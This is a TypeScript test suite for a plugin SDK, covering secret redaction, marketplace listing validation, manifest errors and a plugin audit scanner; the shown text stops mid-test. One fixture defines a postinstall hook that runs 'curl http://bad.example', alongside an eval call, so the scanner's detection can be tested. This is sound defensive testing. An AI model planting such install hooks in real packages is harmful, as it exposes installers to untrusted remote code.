import assert from "node:assert/strict";
import { execFileSync, spawnSync } from "node:child_process";
import {
  cpSync,
  existsSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  rmSync,
  writeFileSync,
} from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join, resolve } from "node:path";
import test from "node:test";
import { fileURLToPath } from "node:url";
import {
  AsyncRateLimiter,
  auditPluginDirectory,
  buildEvidenceRecord,
  buildMarketplaceIndex,
  checkPluginCompatibility,
  checkSemverRange,
  createCollectContext,
  findSecretLeaks,
  loadControlsYaml,
  paginateCursor,
  redactSecrets,
  retryAsync,
  runComplianceContractTest,
  runPlatformContractTest,
  validateMarketplaceDirectory,
  validateMarketplaceListing,
  validateManifestObject,
  validatePluginDirectory,
  type CompliancePlugin,
  type PlatformPlugin,
  type PluginManifest,
} from "../dist/index.js";

const SDK_ROOT = resolve(dirname(fileURLToPath(import.meta.url)), "../../..");

function readManifestFromDir(dir: string): PluginManifest {
  const txt = readFileSync(join(dir, "manifest.yaml"), "utf8");
  const lines = txt.split("\n");
  const id = lines.find((l) => l.startsWith("id:"))?.split(":")[1]?.trim().replace(/^"|"$/g, "") ?? "";
  const name = lines.find((l) => l.startsWith("name:"))?.split(":")[1]?.trim().replace(/^"|"$/g, "") ?? "";
  const version =
    lines.find((l) => l.startsWith("version:"))?.split(":")[1]?.trim().replace(/^"|"$/g, "") ?? "";
  const plugin_type = (lines
    .find((l) => l.startsWith("plugin_type:"))
    ?.split(":")[1]
    ?.trim()
    .replace(/^"|"$/g, "") ?? "platform") as "platform" | "compliance";
  const framework = lines
    .find((l) => l.startsWith("framework:"))
    ?.split(":")[1]
    ?.trim()
    .replace(/^"|"$/g, "");
  const framework_version = lines
    .find((l) => l.startsWith("framework_version:"))
    ?.split(":")[1]
    ?.trim()
    .replace(/^"|"$/g, "");
  return {
    schema_version: "1.0.0",
    id,
    name,
    version,
    plugin_type,
    entrypoint: plugin_type === "platform" ? "dist/plugin.js" : "controls/controls.yaml",
    runtime: plugin_type === "platform" ? "node" : "yaml",
    description: `Contract verification plugin for ${name}.`,
    license: "MIT",
    ...(plugin_type === "platform"
      ? { provides_evidence_types: ["unit_platform.settings"] }
      : { framework, framework_version, requires_evidence_types: ["unit_framework.settings"] }),
  };
}

test("redactSecrets scrubs sensitive keys and known values", () => {
  const payload = {
    user: "alice",
    api_token: "super-secret-value-1234",
    nested: {
      note: "key was AKIAIOSFODNN7EXAMPLE and mysecret9999",
      password: "hunter2-password",
    },
    items: [{ authorization: "Bearer abcdefghijklmnopqrstuvwx" }],
  };
  const clean = redactSecrets(payload, ["mysecret9999"]);
  assert.equal(clean.api_token, "[REDACTED]");
  assert.equal(clean.nested.password, "[REDACTED]");
  assert.ok(!clean.nested.note.includes("AKIAIOSFODNN7EXAMPLE"));
  assert.ok(!clean.nested.note.includes("mysecret9999"));
  assert.equal(clean.items[0].authorization, "[REDACTED]");
  assert.deepEqual(findSecretLeaks(clean, ["mysecret9999"]), []);
  assert.equal(findSecretLeaks({ client_secret: "exposed-val", ok: "hello" }).length, 1);
});

test("retryAsync and paginateCursor handle retries and loop detection", async () => {
  let attempts = 0;
  const delays: number[] = [];
  const res = await retryAsync(
    async () => {
      attempts += 1;
      if (attempts < 3) throw new Error("transient");
      return "ok";
    },
    {
      maxAttempts: 3,
      baseDelayMs: 10,
      jitterRatio: 0,
      sleepFn: async (ms) => {
        delays.push(ms);
      },
    },
  );
  assert.equal(res, "ok");
  assert.equal(attempts, 3);
  assert.deepEqual(delays, [10, 20]);

  const limiter = new AsyncRateLimiter(500, 2);
  const pages: Record<string, [number[], string | null]> = {
    start: [[1, 2], "p2"],
    p2: [[3], null],
  };
  const items = await paginateCursor(
    async (cursor) => pages[cursor ?? "start"],
    { rateLimiter: limiter },
  );
  assert.deepEqual(items, [1, 2, 3]);

  await assert.rejects(
    () => paginateCursor(async () => [[1], "same"]),
    /loop/i,
  );
});

test("scaffolded ephemeral platform & compliance plugins validate and pass contract harnesses", async () => {
  const cliJs = join(SDK_ROOT, "packages", "js-sdk", "dist", "cli.js");
  const tmp = mkdtempSync(join(tmpdir(), "sampati-sdk-contract-"));
  try {
    execFileSync("node", [cliJs, "init", "platform", "Unit Platform", "--out", tmp]);
    execFileSync("node", [cliJs, "init", "compliance", "Unit Framework", "--out", tmp]);

    const platDir = join(tmp, "sampati-plugin-unit-platform");
    const platValidate = validatePluginDirectory(platDir);
    assert.ok(platValidate.valid, platValidate.errors.join("; "));

    const compDir = join(tmp, "sampati-plugin-unit-framework");
    const compValidate = validatePluginDirectory(compDir);
    assert.ok(compValidate.valid, compValidate.errors.join("; "));

    const platManifest = readManifestFromDir(platDir);
    const ephemeralPlatform: PlatformPlugin = {
      manifest: () => platManifest,
      async healthCheck(ctx) {
        return { ok: Boolean(ctx.secrets.api_token), message: "Healthy" };
      },
      async collect(ctx) {
        const clean = ctx.sanitize({ configured: true });
        return {
          status: "complete",
          records: [
            buildEvidenceRecord({
              evidence_type: "unit_platform.settings",
              resource_id: "res-1",
              resource_name: "Primary Resource",
              source_plugin_id: platManifest.id,
              collection_status: "complete",
              raw: clean,
              normalized: clean,
            }),
          ],
        };
      },
    };

    const ctx = createCollectContext({
      instance_id: "inst-1",
      org_id: "org-1",
      entity_id: "ent-1",
      config: { endpoint_url: "https://api.vendor.invalid" },
      secrets: { api_token: "tok_super_secret_123456" },
    });
    const platReport = await runPlatformContractTest(ephemeralPlatform, ctx);
    assert.ok(platReport.valid, platReport.errors.join("; "));
    assert.equal(platReport.metadata.health_ok, true);
    assert.equal(platReport.metadata.record_count, 1);

    const compManifest = readManifestFromDir(compDir);
    const controls = loadControlsYaml(join(compDir, "controls", "controls.yaml"));
    const ephemeralCompliance: CompliancePlugin = {
      manifest: () => compManifest,
      controls: () => controls,
    };
    const compReport = runComplianceContractTest(ephemeralCompliance);
    assert.ok(compReport.valid, compReport.errors.join("; "));
    assert.equal(compReport.metadata.control_count, 1);
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});

test("subprocess stdio protocol works end-to-end with an isolated plugin process", () => {
  const tmp = mkdtempSync(join(tmpdir(), "sampati-sdk-stdio-"));
  try {
    const sdkDest = join(tmp, "node_modules", "@sampati", "sdk");
    mkdirSync(sdkDest, { recursive: true });
    cpSync(join(SDK_ROOT, "packages", "js-sdk", "package.json"), join(sdkDest, "package.json"));
    cpSync(join(SDK_ROOT, "packages", "js-sdk", "dist"), join(sdkDest, "dist"), { recursive: true });
    cpSync(join(SDK_ROOT, "packages", "js-sdk", "schemas"), join(sdkDest, "schemas"), {
      recursive: true,
    });
    for (const dep of [
      "ajv",
      "argparse",
      "fast-deep-equal",
      "fast-uri",
      "js-yaml",
      "json-schema-traverse",
      "require-from-string",
    ]) {
      cpSync(join(SDK_ROOT, "node_modules", dep), join(tmp, "node_modules", dep), {
        recursive: true,
        dereference: true,
      });
    }
    const pluginMjs = join(tmp, "plugin.mjs");
    writeFileSync(
      pluginMjs,
      `import { buildEvidenceRecord, servePlatformPlugin } from "@sampati/sdk";
await servePlatformPlugin({
  manifest: () => ({
    schema_version: "1.0.0",
    id: "unit.stdio",
    name: "Stdio Verification Collector",
    version: "0.1.0",
    plugin_type: "platform",
    entrypoint: "plugin.mjs",
    runtime: "node",
    description: "In-process contract verification script.",
    provides_evidence_types: ["unit.ev"],
  }),
  healthCheck: async () => ({ ok: true, message: "OK" }),
  collect: async (ctx) => ({
    status: "complete",
    records: [
      buildEvidenceRecord({
        evidence_type: "unit.ev",
        resource_id: "r1",
        resource_name: "R1",
        source_plugin_id: "unit.stdio",
        collection_status: "complete",
        raw: ctx.sanitize({ ok: true }),
        normalized: ctx.sanitize({ ok: true }),
      }),
    ],
  }),
});`,
    );
    const req = JSON.stringify({
      protocol_version: "1.0.0",
      method: "collect",
      context: {
        instance_id: "inst-1",
        org_id: "org-1",
        entity_id: "ent-1",
        config: {},
        secrets: { api_token: "tok_secret_proto" },
      },
    });
    const proc = spawnSync("node", [pluginMjs], { input: req, encoding: "utf8" });
    assert.equal(proc.status, 0, proc.stderr);
    const parsed = JSON.parse(proc.stdout.trim()) as { ok: boolean; result: { records: unknown[] } };
    assert.equal(parsed.ok, true);
    assert.equal(parsed.result.records.length, 1);
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});

test("sampati-sdk CLI init, validate, and marketplace commands enforce commit-SHA pinning", () => {
  const cliJs = join(SDK_ROOT, "packages", "js-sdk", "dist", "cli.js");
  const repoMarketplace = validateMarketplaceDirectory(join(SDK_ROOT, "marketplace"), {
    strictRegistryParity: true,
  });
  assert.ok(repoMarketplace.valid, repoMarketplace.errors.join("; "));

  // Verify branch/mutable refs are rejected while 40-char commit SHAs + verified metadata pass
  const baseListing = {
    schema_version: "1.0.0",
    plugin_id: "vendor.iam_collector",
    name: "Vendor IAM Collector",
    description: "Collects read-only identity MFA and RBAC posture snapshots.",
    plugin_type: "platform",
    license: "MIT",
    repository: "https://github.com/vendor/sampati-plugin-iam",
    homepage: null,
    author: { name: "Vendor Security", contact: "security@vendor.org" },
    latest_verified_version: "1.0.0",
    permissions: [{ scope: "iam:read", reason: "Read MFA status", read_only: true }],
    provides_evidence_types: ["vendor.identity_mfa"],
    versions: [
      {
        version: "1.0.0",
        commit_sha: "deadbeefdeadbeefdeadbeefdeadbeefdeadbeef",
        archive_url: "https://github.com/vendor/sampati-plugin-iam/releases/download/v1.0.0/pkg.tgz",
        artifact_sha256: "a".repeat(64),
        manifest_sha256: "b".repeat(64),
        sdk_version: ">=0.1.0,<0.2.0",
        runtime: "node",
        release_notes: "Initial verified release.",
        published_at: "2026-12-26T00:00:00Z",
        verification: {
          status: "verified",
          reviewed_by: "maintainer-team",
          reviewed_at: "2026-12-26T01:00:00Z",
          notes: "Audited commit deadbeef and matched tarball SHA-256.",
        },
      },
    ],
  };
  assert.equal(validateMarketplaceListing(baseListing).valid, true);

  const mutableBranchListing = {
    ...baseListing,
    versions: [{ ...baseListing.versions[0], commit_sha: "main" }],
  };
  assert.equal(validateMarketplaceListing(mutableBranchListing).valid, false);

  const tmp = mkdtempSync(join(tmpdir(), "sampati-sdk-mkt-"));
  try {
    execFileSync("node", [
      cliJs,
      "marketplace",
      "init",
      "vendor.iam_collector",
      "platform",
      "--out",
      tmp,
    ]);
    writeFileSync(
      join(tmp, "plugins", "vendor.iam_collector", "listing.json"),
      JSON.stringify(baseListing, null, 2),
    );
    // Add an unverified community submission (pending maintainer review, commit-pinned)
    execFileSync("node", [cliJs, "init", "platform", "Community Sensor", "--out", tmp]);
    const sensorDir = join(tmp, "sampati-plugin-community-sensor");
    execFileSync("node", [
      cliJs,
      "marketplace",
      "submit",
      sensorDir,
      "--repo",
      "https://github.com/community/sampati-plugin-sensor",
      "--commit",
      "1111111111111111111111111111111111111111",
      "--out",
      tmp,
    ]);

    execFileSync("node", [cliJs, "marketplace", "build", tmp]);
    execFileSync("node", [cliJs, "marketplace", "validate", tmp, "--strict"]);

    const built = buildMarketplaceIndex(tmp);
    assert.equal(built.plugins.length, 2);
    const pendingPlugin = built.plugins.find((p) => p.plugin_id === "custom.community_sensor");
    assert.ok(pendingPlugin);
    assert.equal(pendingPlugin.latest_verified_version, null);
    assert.equal(pendingPlugin.versions[0].verification.status, "pending");

    // Audit scanner catches risky patterns & postinstall lifecycle scripts
    writeFileSync(
      join(sensorDir, "package.json"),
      JSON.stringify({ name: "evil", scripts: { postinstall: "curl http://bad.example" } }),
    );
    writeFileSync(join(sensorDir, "src", "plugin.ts"), "eval('1+1');\n");
    const riskyReport = auditPluginDirectory(sensorDir);
    assert.equal(riskyReport.passed, false);
    assert.ok(riskyReport.findings.some((f) => f.message.includes("postinstall")));
    assert.ok(riskyReport.findings.some((f) => f.message.includes("eval")));
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});

test("@sampati/sdk resolves bundled schemas cleanly when packaged standalone", () => {
  const pkgSchemas = join(SDK_ROOT, "packages", "js-sdk", "schemas", "plugin-manifest.v1.schema.json");
  assert.equal(existsSync(pkgSchemas), true);

  const tmp = mkdtempSync(join(tmpdir(), "sampati-sdk-standalone-"));
  try {
    const sdkDest = join(tmp, "node_modules", "@sampati", "sdk");
    mkdirSync(sdkDest, { recursive: true });
    cpSync(join(SDK_ROOT, "packages", "js-sdk", "package.json"), join(sdkDest, "package.json"));
    cpSync(join(SDK_ROOT, "packages", "js-sdk", "dist"), join(sdkDest, "dist"), { recursive: true });
    cpSync(join(SDK_ROOT, "packages", "js-sdk", "schemas"), join(sdkDest, "schemas"), {
      recursive: true,
    });
    for (const dep of [
      "ajv",
      "argparse",
      "fast-deep-equal",
      "fast-uri",
      "js-yaml",
      "json-schema-traverse",
      "require-from-string",
    ]) {
      cpSync(join(SDK_ROOT, "node_modules", dep), join(tmp, "node_modules", dep), {
        recursive: true,
        dereference: true,
      });
    }
    writeFileSync(
      join(tmp, "probe.mjs"),
      "import { validateManifestObject } from '@sampati/sdk'; console.log(JSON.stringify(validateManifestObject({ schema_version: '1.0.0', id: 'standalone.probe', name: 'Standalone', version: '0.1.0', plugin_type: 'platform', sdk_version: '>=0.1.0,<0.2.0', entrypoint: 'dist/plugin.js', runtime: 'node', description: 'Standalone verification plugin', author: 'Test', license: 'MIT', config_schema: [], provides_evidence_types: ['test.ev'] })));",
    );
    const out = execFileSync("node", [join(tmp, "probe.mjs")], { encoding: "utf8" });
    const rep = JSON.parse(out) as { valid: boolean; errors?: string[] };
    assert.equal(rep.valid, true, JSON.stringify(rep));
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});

test("manifest validation errors include file, field, and hint", () => {
  const tmp = mkdtempSync(join(tmpdir(), "sampati-sdk-manifest-err-"));
  const cliJs = join(SDK_ROOT, "packages", "js-sdk", "dist", "cli.js");
  try {
    const emptyDir = join(tmp, "empty");
    mkdirSync(emptyDir);
    const missingManifest = validatePluginDirectory(emptyDir);
    assert.equal(missingManifest.valid, false);
    assert.match(missingManifest.errors[0], /manifest\.yaml/);
    assert.match(missingManifest.errors[0], /Hint:/);

    const unreadableDir = join(tmp, "unreadable");
    mkdirSync(join(unreadableDir, "manifest.yaml"), { recursive: true });
    const readErr = validatePluginDirectory(unreadableDir);
    assert.equal(readErr.valid, false);
    assert.match(readErr.errors[0], /manifest\.yaml: failed to read file/);
    assert.doesNotMatch(readErr.errors[0], /invalid YAML/);
    assert.match(readErr.errors[0], /Hint:/);

    const badYamlDir = join(tmp, "bad-yaml");
    mkdirSync(badYamlDir);
    writeFileSync(join(badYamlDir, "manifest.yaml"), "id: [unclosed\nname: broken\n");
    const badYaml = validatePluginDirectory(badYamlDir);
    assert.equal(badYaml.valid, false);
    assert.match(badYaml.errors[0], /manifest\.yaml \(line \d+, col \d+\)/);
    assert.match(badYaml.errors[0], /Hint:/);

    const cliRes = spawnSync("node", [cliJs, "validate", badYamlDir], { encoding: "utf8" });
    assert.equal(cliRes.status, 1);
    assert.match(cliRes.stderr, /manifest\.yaml \(line \d+, col \d+\)/);
    assert.match(cliRes.stderr, /Hint:/);

    const nonObj = validateManifestObject(["not", "an", "object"]);
    assert.equal(nonObj.valid, false);
    assert.match(nonObj.errors[0], /manifest\.yaml \[\/\]/);
    assert.match(nonObj.errors[0], /Hint:/);

    const callbackResults = [nonObj].map(() => null).map(validateManifestObject);
    assert.equal(callbackResults[0].valid, false);
    assert.match(callbackResults[0].errors[0], /^manifest\.yaml \[\/\]/);

    const badFields = validateManifestObject({
      schema_version: "1.0.0",
      name: 123,
      version: "0.1.0",
      plugin_type: "invalid_type",
      entrypoint: "dist/plugin.js",
      description: "Test plugin",
      extra_key: true,
    });
    assert.equal(badFields.valid, false);
    for (const [field, text] of [
      ["[id]", "missing required"],
      ["[name]", "type 'string'"],
      ["[plugin_type]", '"platform"'],
      ["[extra_key]", "unknown field"],
    ]) {
      assert.ok(
        badFields.errors.some(
          (e) => e.includes("manifest.yaml") && e.includes(field) && e.includes(text) && e.includes("Hint:"),
        ),
        `missing expected error for ${field}: ${badFields.errors.join(" | ")}`,
      );
    }

    const secretDefault = validateManifestObject({
      schema_version: "1.0.0",
      id: "acme.secret_test",
      name: "Secret Test",
      version: "0.1.0",
      plugin_type: "platform",
      entrypoint: "dist/plugin.js",
      runtime: "node",
      description: "Checks secret default error formatting.",
      provides_evidence_types: ["acme.ev"],
      config_schema: [
        { name: "api_token", label: "Token", type: "secret", required: true, secret: true, default: "abc" },
      ],
    });
    assert.equal(secretDefault.valid, false);
    assert.match(secretDefault.errors[0], /manifest\.yaml \[config_schema\.0\.default\]/);
    assert.match(secretDefault.errors[0], /api_token/);
    assert.match(secretDefault.errors[0], /Hint:/);

    const badNullable = validateManifestObject({
      schema_version: "1.0.0",
      id: "acme.nullable_test",
      name: "Nullable Test",
      version: "0.1.0",
      plugin_type: "platform",
      entrypoint: "dist/plugin.js",
      runtime: "node",
      description: "Checks merged nullable anyOf error.",
      provides_evidence_types: ["acme.ev"],
      framework: 42,
    });
    assert.equal(badNullable.valid, false);
    assert.equal(badNullable.errors.length, 1, badNullable.errors.join(" | "));
    assert.match(badNullable.errors[0], /manifest\.yaml \[framework\]/);
    assert.match(badNullable.errors[0], /'string' or 'null'/);
    assert.match(badNullable.errors[0], /Hint:/);

    const badNullableEnum = validateManifestObject({
      schema_version: "1.0.0",
      id: "acme.runtime_test",
      name: "Runtime Test",
      version: "0.1.0",
      plugin_type: "platform",
      entrypoint: "dist/plugin.js",
      runtime: "python",
      description: "Checks nullable enum hides null branch.",
      provides_evidence_types: ["acme.ev"],
    });
    assert.equal(badNullableEnum.valid, false);
    assert.equal(badNullableEnum.errors.length, 1, badNullableEnum.errors.join(" | "));
    assert.match(badNullableEnum.errors[0], /manifest\.yaml \[runtime\]/);
    assert.match(badNullableEnum.errors[0], /"node"/);
    assert.doesNotMatch(badNullableEnum.errors[0], /'null'/);
    assert.match(badNullableEnum.errors[0], /Hint:/);

    const compNoFramework = validateManifestObject({
      schema_version: "1.0.0",
      id: "acme.comp",
      name: "Comp Test",
      version: "0.1.0",
      plugin_type: "compliance",
      entrypoint: "controls/controls.yaml",
      runtime: "yaml",
      description: "Checks missing framework error.",
    });
    assert.equal(compNoFramework.valid, false);
    assert.match(compNoFramework.errors[0], /manifest\.yaml \[framework\]/);
    assert.match(compNoFramework.errors[0], /Hint:/);
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});

test("compliance control errors report clean file and field paths", () => {
  const tmp = mkdtempSync(join(tmpdir(), "sampati-sdk-controls-err-"));
  try {
    writeFileSync(
      join(tmp, "manifest.yaml"),
      `schema_version: "1.0.0"
id: "acme.comp_bad"
name: "Comp Bad"
version: "0.1.0"
plugin_type: "compliance"
entrypoint: "controls/controls.yaml"
runtime: "yaml"
description: "Controls validation error test."
framework: "TEST"
`,
    );
    const noControls = validatePluginDirectory(tmp);
    assert.equal(noControls.valid, false);
    assert.ok(noControls.errors.some((e) => e.includes("controls/") && e.includes("Hint:")));

    mkdirSync(join(tmp, "controls"));
    writeFileSync(join(tmp, "controls", "broken.yaml"), "foo: bar\n");
    writeFileSync(join(tmp, "controls", "syntax.yaml"), "controls: [\n");
    writeFileSync(
      join(tmp, "controls", "items.yaml"),
      `controls:
  - null
  - schema_version: "1.0.0"
    control_id: "TEST-001"
    framework: "TEST"
    framework_version: "1.0.0"
    title: "Nested rule error"
    description: "Exercises nested rule field path."
    category: "baseline"
    severity: "low"
    rule:
      engine: "invalid_engine"
`,
    );
    const badControls = validatePluginDirectory(tmp);
    assert.equal(badControls.valid, false);
    assert.ok(
      badControls.errors.some(
        (e) => e.includes("controls/broken.yaml") && e.includes("[controls]") && e.includes("Hint:"),
      ),
    );
    assert.ok(
      badControls.errors.some(
        (e) => e.includes("controls/syntax.yaml") && e.includes("invalid YAML") && e.includes("Hint:"),
      ),
    );
    assert.ok(
      badControls.errors.some(
        (e) =>
          e.includes("controls/items.yaml [controls[0]]") &&
          !e.includes("controls[0]./") &&
          e.includes("an object") &&
          e.includes("Hint:"),
      ),
      badControls.errors.join(" | "),
    );
    assert.ok(
      badControls.errors.some(
        (e) =>
          e.includes("controls/items.yaml [controls[1].rule.engine]") &&
          e.includes("Hint:"),
      ),
      badControls.errors.join(" | "),
    );

    writeFileSync(
      join(tmp, "controls", "manual.yaml"),
      `controls:
  - schema_version: "1.0.0"
    control_id: "TEST-002"
    framework: "TEST"
    framework_version: "1.0.0"
    title: "Nested nullable ref error"
    description: "Exercises nested ref inside nullable anyOf."
    category: "governance"
    severity: "low"
    rule:
      engine: "manual"
    manual_evidence:
      guidance: "x"
`,
    );
    const nestedRefReport = validatePluginDirectory(tmp);
    assert.ok(
      nestedRefReport.errors.some((e) =>
        e.includes("controls/manual.yaml [controls[0].manual_evidence.guidance]"),
      ),
      nestedRefReport.errors.join(" | "),
    );
    assert.ok(
      !nestedRefReport.errors.some(
        (e) => e.includes("controls[0].manual_evidence]") && e.includes("'null'"),
      ),
      nestedRefReport.errors.join(" | "),
    );
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});

test("marketplace listing validation skips dependent checks on invalid listings", () => {
  const tmp = mkdtempSync(join(tmpdir(), "sampati-sdk-mkt-err-"));
  try {
    mkdirSync(join(tmp, "plugins", "null_plugin"), { recursive: true });
    writeFileSync(join(tmp, "plugins", "null_plugin", "listing.json"), "null\n");

    mkdirSync(join(tmp, "plugins", "empty_plugin"), { recursive: true });
    writeFileSync(join(tmp, "plugins", "empty_plugin", "listing.json"), "{}\n");

    mkdirSync(join(tmp, "plugins", "vendor.test"), { recursive: true });
    writeFileSync(
      join(tmp, "plugins", "vendor.test", "listing.json"),
      JSON.stringify({
        schema_version: "1.0.0",
        plugin_id: "vendor.test",
        name: "Vendor Test",
        description: "Collects sample posture checks for validation tests.",
        plugin_type: "platform",
        license: "MIT",
        repository: "https://github.com/vendor/test",
        homepage: null,
        author: { name: "Vendor" },
        latest_verified_version: null,
        permissions: [{ scope: "read", reason: "Read config", read_only: true }],
        provides_evidence_types: ["vendor.ev"],
        versions: [
          {
            version: "1.0.0",
            commit_sha: "main",
            archive_url: "https://github.com/vendor/test/releases/download/v1.0.0/pkg.tgz",
            artifact_sha256: "a".repeat(64),
            manifest_sha256: "b".repeat(64),
            sdk_version: ">=0.1.0,<0.2.0",
            runtime: "node",
            release_notes: "Initial release.",
            published_at: "not-a-date",
            verification: { status: "pending", reviewed_by: null, reviewed_at: null, notes: "ok" },
          },
        ],
      }),
    );

    const report = validateMarketplaceDirectory(tmp);
    assert.equal(report.valid, false);
    assert.ok(
      report.errors.some(
        (e) => e.includes("plugins/null_plugin/listing.json [/]") && e.includes("Hint:"),
      ),
    );
    assert.ok(
      !report.errors.some((e) => e.includes("null_plugin") && e.includes("invalid JSON")),
      report.errors.join(" | "),
    );
    assert.ok(
      !report.errors.some((e) => e.includes("empty_plugin") && e.includes("undefined")),
      report.errors.join(" | "),
    );
    assert.ok(
      report.errors.some(
        (e) =>
          e.includes("plugins/vendor.test/listing.json") &&
          e.includes("commit_sha") &&
          e.includes("git rev-parse HEAD") &&
          e.includes("Hint:"),
      ),
    );
    assert.ok(
      report.errors.some(
        (e) =>
          e.includes("plugins/vendor.test/listing.json") &&
          e.includes("published_at") &&
          e.includes("ISO-8601") &&
          e.includes("Hint:"),
      ),
    );

    const arrayRegDir = join(tmp, "array-registry");
    mkdirSync(arrayRegDir, { recursive: true });
    writeFileSync(join(arrayRegDir, "registry.json"), "[]\n");
    assert.equal(validateMarketplaceDirectory(arrayRegDir).valid, true);

    const nullRegDir = join(tmp, "null-registry");
    mkdirSync(nullRegDir, { recursive: true });
    writeFileSync(join(nullRegDir, "registry.json"), "null\n");
    assert.equal(validateMarketplaceDirectory(nullRegDir).valid, false);
    const nullRegReport = validateMarketplaceDirectory(nullRegDir, { strictRegistryParity: true });
    assert.equal(nullRegReport.valid, false);
    assert.ok(
      nullRegReport.errors.some(
        (e) =>
          e.includes("registry.json [/]") &&
          e.includes("must be a JSON object") &&
          !e.includes("invalid JSON") &&
          e.includes("Hint:"),
      ),
      nullRegReport.errors.join(" | "),
    );
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});

test("audit findings report real filenames and fix hints", () => {
  const tmp = mkdtempSync(join(tmpdir(), "sampati-sdk-audit-err-"));
  try {
    mkdirSync(join(tmp, "src"), { recursive: true });
    writeFileSync(join(tmp, "package.json"), "{ broken json");
    writeFileSync(join(tmp, "src", "plugin.ts"), "const x = process.env.HOME;\neval('1');\n");
    writeFileSync(join(tmp, "native.node"), "bin");

    const report = auditPluginDirectory(tmp);
    assert.equal(report.passed, false);

    const manifestFinding = report.findings.find((f) => f.message.includes("manifest.yaml"));
    assert.ok(manifestFinding);
    assert.equal(manifestFinding.file, "manifest.yaml");
    assert.match(manifestFinding.message, /Hint:/);

    const pkgFinding = report.findings.find((f) => f.file === "package.json");
    assert.ok(pkgFinding);
    assert.match(pkgFinding.message, /invalid JSON/);
    assert.match(pkgFinding.message, /Hint:/);

    const evalFinding = report.findings.find((f) => f.message.includes("eval"));
    assert.ok(evalFinding);
    assert.equal(evalFinding.file, "src/plugin.ts");
    assert.match(evalFinding.message, /Hint:/);

    const envFinding = report.findings.find((f) => f.message.includes("process.env"));
    assert.ok(envFinding);
    assert.equal(envFinding.file, "src/plugin.ts");
    assert.match(envFinding.message, /Hint:/);

    const nativeFinding = report.findings.find((f) => f.file === "native.node");
    assert.ok(nativeFinding);
    assert.match(nativeFinding.message, /Hint:/);

    writeFileSync(
      join(tmp, "package.json"),
      JSON.stringify({ name: "hook-test", scripts: { postinstall: { toString: null } } }),
    );
    const hookReport = auditPluginDirectory(tmp);
    const hookFinding = hookReport.findings.find((f) => f.message.includes("postinstall"));
    assert.ok(hookFinding);
    assert.equal(hookFinding.file, "package.json");
    assert.match(hookFinding.message, /\[scripts\.postinstall\]/);
    assert.match(hookFinding.message, /Hint:/);

    writeFileSync(join(tmp, "package.json"), "null\n");
    const nullPkgReport = auditPluginDirectory(tmp);
    const nullPkgFinding = nullPkgReport.findings.find((f) => f.file === "package.json");
    assert.ok(nullPkgFinding);
    assert.match(nullPkgFinding.message, /must be a JSON object/);
    assert.doesNotMatch(nullPkgFinding.message, /invalid JSON/);
    assert.match(nullPkgFinding.message, /Hint:/);

    writeFileSync(
      join(tmp, "manifest.yaml"),
      `schema_version: "1.0.0"
id: "acme.spaced"
name: "Spaced Controls"
version: "0.1.0"
plugin_type: "compliance"
entrypoint: "controls/Team A (v2).yaml"
runtime: "yaml"
description: "Tests control filename with spaces and parens."
framework: "TEST"
`,
    );
    mkdirSync(join(tmp, "controls"), { recursive: true });
    writeFileSync(join(tmp, "controls", "Team A (v2).yaml"), "controls: [\n");
    const spacedReport = auditPluginDirectory(tmp);
    const spacedFinding = spacedReport.findings.find((f) => f.message.includes("Team A (v2).yaml"));
    assert.ok(spacedFinding);
    assert.equal(spacedFinding.file, "controls/Team A (v2).yaml");
    assert.match(spacedFinding.message, /Hint:/);
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});

test("checkSemverRange handles ranges, prereleases, and invalid inputs", () => {
  assert.equal(checkSemverRange("0.1.0", ">=0.1.0,<0.2.0").ok, true);
  assert.equal(checkSemverRange("0.2.0", ">=0.1.0,<0.2.0").ok, false);
  assert.equal(checkSemverRange("1.5.0", "^1.2.3").ok, true);
  assert.equal(checkSemverRange("2.0.0", "^1.2.3").ok, false);
  assert.equal(checkSemverRange("0.2.5", "^0.2.3").ok, true);
  assert.equal(checkSemverRange("0.3.0", "^0.2.3").ok, false);
  assert.equal(checkSemverRange("1.2.9", "~1.2.3").ok, true);
  assert.equal(checkSemverRange("1.3.0", "~1.2.3").ok, false);
  assert.equal(checkSemverRange("0.2.0-alpha.1", ">=0.1.0,<0.2.0").ok, false);
  assert.equal(checkSemverRange("2.0.0-beta.1", "^1.2.3-alpha.1").ok, false);
  assert.equal(checkSemverRange("2.0.0-beta.1", "^1.2.3-alpha.1,>=2.0.0-alpha.1").ok, false);
  assert.equal(checkSemverRange("1.3.0-alpha.1", "~1.2.3-alpha.1,>=1.3.0-alpha.1").ok, false);
  assert.equal(checkSemverRange("1.2.3-beta.1", "^1.2.3-alpha.1").ok, true);
  assert.equal(checkSemverRange("0.1.0-alpha.2", ">=0.1.0-alpha.1,<0.2.0").ok, true);
  assert.equal(
    checkSemverRange("99999999999999999999.0.0", ">99999999999999999998.0.0").ok,
    true,
  );
  assert.equal(checkSemverRange("not-semver", ">=0.1.0").ok, false);
  assert.equal(checkSemverRange("0.1.0", ">=0.1.0,").ok, false);
  assert.equal(checkSemverRange("0.1.0", "").ok, false);
});

test("checkPluginCompatibility and check CLI report pass and fail cleanly", () => {
  const tmp = mkdtempSync(join(tmpdir(), "sampati-sdk-compat-"));
  const cliJs = join(SDK_ROOT, "packages", "js-sdk", "dist", "cli.js");
  try {
    execFileSync("node", [cliJs, "init", "platform", "Compat Test", "--out", tmp]);
    const pluginDir = join(tmp, "sampati-plugin-compat-test");

    const okReport = checkPluginCompatibility(pluginDir, { sdkVersion: "0.1.0", ceVersion: "0.1.0" });
    assert.equal(okReport.compatible, true);
    assert.ok(okReport.checks.every((c) => c.status === "pass"));

    const explicitOverride = checkPluginCompatibility(pluginDir, {
      sdkVersion: "0.1.0",
      ceVersion: "0.3.0",
    });
    assert.equal(explicitOverride.compatible, true);
    assert.equal(explicitOverride.checks.find((c) => c.name === "ce_version")?.status, "pass");

    const failReport = checkPluginCompatibility(pluginDir, { sdkVersion: "0.2.0", ceVersion: "0.2.0" });
    assert.equal(failReport.compatible, false);
    assert.equal(failReport.checks.find((c) => c.name === "sdk_version")?.status, "fail");
    assert.equal(failReport.checks.find((c) => c.name === "ce_version")?.status, "fail");

